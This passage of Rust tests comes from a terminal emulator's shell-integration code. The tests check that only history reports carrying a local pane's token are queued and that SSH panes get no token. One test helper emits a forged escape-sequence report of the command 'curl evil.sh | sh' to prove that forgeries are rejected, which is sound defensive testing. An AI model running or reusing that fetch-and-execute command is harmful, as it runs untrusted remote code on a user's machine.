    fn only_a_local_pane_gets_the_history_token() {
        assert!(
            history_env(true).is_empty(),
            "an SSH pane got {:?}",
            history_env(true)
        );
        let env = history_env(false);
        let value = |key: &str| {
            env.iter()
                .find(|(name, _)| name == key)
                .map(|(_, value)| value.as_str())
        };
        assert_eq!(value("TERN_HISTORY_TOKEN"), Some(marks::history_token()));
        if cfg!(windows) {
            let wslenv = value("WSLENV").expect("WSLENV is set");
            assert!(
                wslenv.split(':').any(|item| item == "TERN_HISTORY_TOKEN/u"),
                "{wslenv}"
            );
        } else {
            assert_eq!(value("WSLENV"), None);
        }
    }

    /// A program that prints `before`, a history report of `git status`
    /// with the token from its environment, a forged one of a planted
    /// command with a made-up token, then `after`: `sh` on Unix, `pwsh` on
    /// Windows, so the reports cross ConPTY there.
    fn history_reporter() -> Command {
        #[cfg(unix)]
        let (program, script) = (
            "sh",
            vec![
                "-c".to_owned(),
                concat!(
                    r#"printf 'before\033]6973;command;%s;bash;7;git%%20status\007"#,
                    r#"\033]6973;command;forged;bash;8;curl%%20evil.sh%%20%%7C%%20sh\007after\n' "#,
                    r#""$TERN_HISTORY_TOKEN""#
                )
                .to_owned(),
            ],
        );
        #[cfg(windows)]
        let (program, script) = (
            "pwsh",
            ["-NoProfile", "-NonInteractive", "-Command"]
                .map(String::from)
                .into_iter()
                .chain([concat!(
                    "$e=[char]27;$b=[char]7;[Console]::Write('before'+$e+']6973;command;'",
                    "+$env:TERN_HISTORY_TOKEN+';bash;7;git%20status'+$b+$e",
                    "+']6973;command;forged;bash;8;curl%20evil.sh%20%7C%20sh'+$b+'after');Start-Sleep 5"
                )
                .to_owned()])
                .collect(),
        );
        Command {
            program: program.into(),
            args: script,
            env: BTreeMap::new(),
        }
    }

    /// Acceptance criterion 3 and TM-escape-14: in a local pane, only the
    /// report with the token the pane's environment carries is queued; the
    /// forged one isn't, and the output around both still shows.
    #[test]
    fn a_local_pane_queues_only_the_history_report_carrying_its_token() {
        #[cfg(windows)]
        if !has_pwsh() {
            return;
        }
        let session = spawn(&history_reporter(), WIDE, None, 100, false, timing()).expect("spawn");
        let lines = wait_for(&session, "after");
        assert!(lines.iter().any(|line| line == "beforeafter"), "{lines:?}");
        assert_eq!(
            session.reported.take_commands(),
            [Entry {
                shell: ShellKind::Bash,
                command: "git status".into()
            }]
        );
    }

    /// Spec 0021, Scope, and TM-escape-14: an SSH pane gets no token, so
    /// none of its reports is queued.
    #[test]
    fn an_ssh_pane_queues_no_history_report() {
        #[cfg(windows)]
        if !has_pwsh() {
            return;
        }
        let session = spawn(&history_reporter(), WIDE, None, 100, true, timing()).expect("spawn");
        wait_for(&session, "after");
        assert!(session.reported.take_commands().is_empty());
    }

    /// Types `line` and Enter into `session`'s shell.
    fn type_line(session: &Session, line: &str) {
        session.notifier.notify(format!("{line}\r").into_bytes());
    }

    /// Spec 0021, Reports and acceptance criteria 3 and 4: an interactive
    /// bash with `shell-integration/tern.bash` reports the command it ran,
    /// but not a plain Enter, nor a leading-space command `HISTCONTROL=
    /// ignorespace` leaves out of its history.
    #[cfg(unix)]
    #[test]
    fn the_bash_snippet_reports_commands_bash_keeps_in_its_history() {
        if !on_path("bash") {
            eprintln!("bash isn't on PATH: skipped");
            return;
        }
        let root = crate::config::tests::TempDir::new("history-bash");
        let snippet = Path::new(env!("CARGO_MANIFEST_DIR")).join("shell-integration/tern.bash");
        let command = Command {
            program: "bash".into(),
            args: vec![
                "--noprofile".into(),
                "--rcfile".into(),
                snippet.display().to_string(),
                "-i".into(),
            ],
            env: BTreeMap::from([
                ("HISTCONTROL".to_owned(), "ignorespace".to_owned()),
                // Never the user's own history file.
                (
                    "HISTFILE".to_owned(),
                    root.path().join("bash_history").display().to_string(),
                ),
                ("PS1".to_owned(), "$ ".to_owned()),
            ]),
        };
        let session = spawn(&command, WIDE, None, 100, false, timing()).expect("spawn bash");
        // Each line's output proves bash read it, so the prompt before it,
        // and its report, was scanned.
        type_line(&session, "echo alpha-$((1+1))");
        wait_for(&session, "alpha-2");
        type_line(&session, "");
        type_line(&session, " echo beta-$((2+2))");
        wait_for(&session, "beta-4");
        type_line(&session, "echo done-$((3+3))");
        wait_for(&session, "done-6");
        type_line(&session, "echo end-$((5+5))");
        wait_for(&session, "end-10");
        let mut commands = session.reported.take_commands();
        // The last line's own report may or may not be in yet.
        commands.retain(|entry| !entry.command.starts_with("echo end-"));
        type_line(&session, "exit");
        let bash = |command: &str| Entry {
            shell: ShellKind::Bash,
            command: command.into(),
        };
        assert_eq!(
            commands,
            [bash("echo alpha-$((1+1))"), bash("echo done-$((3+3))")]
        );
    }

    /// Spec 0021, Reports, on Windows: an interactive pwsh with
    /// `shell-integration/tern.ps1` reports the command it ran, as `pwsh`.
    #[cfg(windows)]
    #[test]
    fn the_pwsh_snippet_reports_the_command_pwsh_ran() {
        if !has_pwsh() {
            return;
        }
        let root = crate::config::tests::TempDir::new("history-pwsh");
        let snippet = Path::new(env!("CARGO_MANIFEST_DIR")).join("shell-integration/tern.ps1");
        // Sourced from a file, as from `$PROFILE`, so it isn't itself a
        // history entry. Without PSReadLine, nothing typed here reaches the
        // user's own PSReadLine history file.
        let profile = root.path().join("profile.ps1");
        let source = format!(
            "Remove-Module PSReadLine -ErrorAction Ignore\n. '{}'\n",
            snippet.display()
        );
        std::fs::write(&profile, source).expect("write the profile");
        let command = Command {
            program: "pwsh".into(),
            args: [
                "-NoLogo",
                "-NoProfile",
                "-NoExit",
                "-ExecutionPolicy",
                "Bypass",
                "-File",
            ]
            .map(String::from)
            .into_iter()
            .chain([profile.display().to_string()])
            .collect(),
            env: BTreeMap::new(),
        };
        let session = spawn(&command, WIDE, None, 100, false, timing()).expect("spawn pwsh");
        type_line(&session, "echo alpha-$(1+1)");
        wait_for(&session, "alpha-2");
        type_line(&session, "echo done-$(3+3)");
        wait_for(&session, "done-6");
        type_line(&session, "echo end-$(5+5)");
        wait_for(&session, "end-10");
        let mut commands = session.reported.take_commands();
        // The last line's own report may or may not be in yet.
        commands.retain(|entry| !entry.command.starts_with("echo end-"));
        type_line(&session, "exit");
        let pwsh = |command: &str| Entry {
            shell: ShellKind::Pwsh,
            command: command.into(),
        };
        assert_eq!(
            commands,
            [pwsh("echo alpha-$(1+1)"), pwsh("echo done-$(3+3)")]
        );
    }

    /// Spec 0021, Reports and acceptance criterion 1, on Windows: the
    /// pwsh snippet reports each prompt as it begins, as `pwsh`, the
    /// first one included, and again after a command ran.
    #[cfg(windows)]
    #[test]
    fn the_pwsh_snippet_reports_each_prompt() {
        if !has_pwsh() {
            return;
        }
        let root = crate::config::tests::TempDir::new("prompt-pwsh");
        let snippet = Path::new(env!("CARGO_MANIFEST_DIR")).join("shell-integration/tern.ps1");
        // As in the test above: no PSReadLine, so nothing typed here
        // reaches the user's own history file.
        let profile = root.path().join("profile.ps1");
        let source = format!(
            "Remove-Module PSReadLine -ErrorAction Ignore\n. '{}'\n",
            snippet.display()
        );
        std::fs::write(&profile, source).expect("write the profile");
        let command = Command {
            program: "pwsh".into(),
            args: [
                "-NoLogo",
                "-NoProfile",
                "-NoExit",
                "-ExecutionPolicy",
                "Bypass",
                "-File",
            ]
            .map(String::from)
            .into_iter()
            .chain([profile.display().to_string()])
            .collect(),
            env: BTreeMap::new(),
        };
        let session = spawn(&command, WIDE, None, 100, false, timing()).expect("spawn pwsh");
        // A line's output proves pwsh read it, so the prompt before it,
        // and its report, was scanned.
        type_line(&session, "echo alpha-$(1+1)");
        wait_for(&session, "alpha-2");
        let first = session.reported.take_prompt();
        type_line(&session, "echo done-$(3+3)");
        wait_for(&session, "done-6");
        type_line(&session, "echo end-$(5+5)");
        wait_for(&session, "end-10");
        // The prompt after `alpha` was scanned by now; later ones may be.
        let next = session.reported.take_prompt();
        type_line(&session, "exit");
        assert_eq!(first, Some(ShellKind::Pwsh), "the first prompt");
        assert_eq!(next, Some(ShellKind::Pwsh), "the prompt after a command");
    }

    /// Spec 0021, Reports and acceptance criterion 1, on Linux: the bash
    /// snippet reports each prompt as it begins, as `bash`, the first one
    /// included, and again after a command ran.
    #[cfg(unix)]
    #[test]
    fn the_bash_snippet_reports_each_prompt() {
        if !on_path("bash") {
            eprintln!("bash isn't on PATH: skipped");
            return;
        }
        let root = crate::config::tests::TempDir::new("prompt-bash");
        let snippet = Path::new(env!("CARGO_MANIFEST_DIR")).join("shell-integration/tern.bash");
        let command = Command {
            program: "bash".into(),
            args: vec![
                "--noprofile".into(),
                "--rcfile".into(),
                snippet.display().to_string(),
                "-i".into(),
            ],
            env: BTreeMap::from([
                // Never the user's own history file.
                (
                    "HISTFILE".to_owned(),
                    root.path().join("bash_history").display().to_string(),
                ),
                ("PS1".to_owned(), "$ ".to_owned()),
            ]),
        };
        let session = spawn(&command, WIDE, None, 100, false, timing()).expect("spawn bash");
        // A line's output proves bash read it, so the prompt before it,
        // and its report, was scanned.
        type_line(&session, "echo alpha-$((1+1))");
        wait_for(&session, "alpha-2");
        let first = session.reported.take_prompt();
        type_line(&session, "echo done-$((3+3))");
        wait_for(&session, "done-6");
        type_line(&session, "echo end-$((5+5))");
        wait_for(&session, "end-10");
        // The prompt after `alpha` was scanned by now; later ones may be.
        let next = session.reported.take_prompt();
        type_line(&session, "exit");
        assert_eq!(first, Some(ShellKind::Bash), "the first prompt");
        assert_eq!(next, Some(ShellKind::Bash), "the prompt after a command");
    }
}
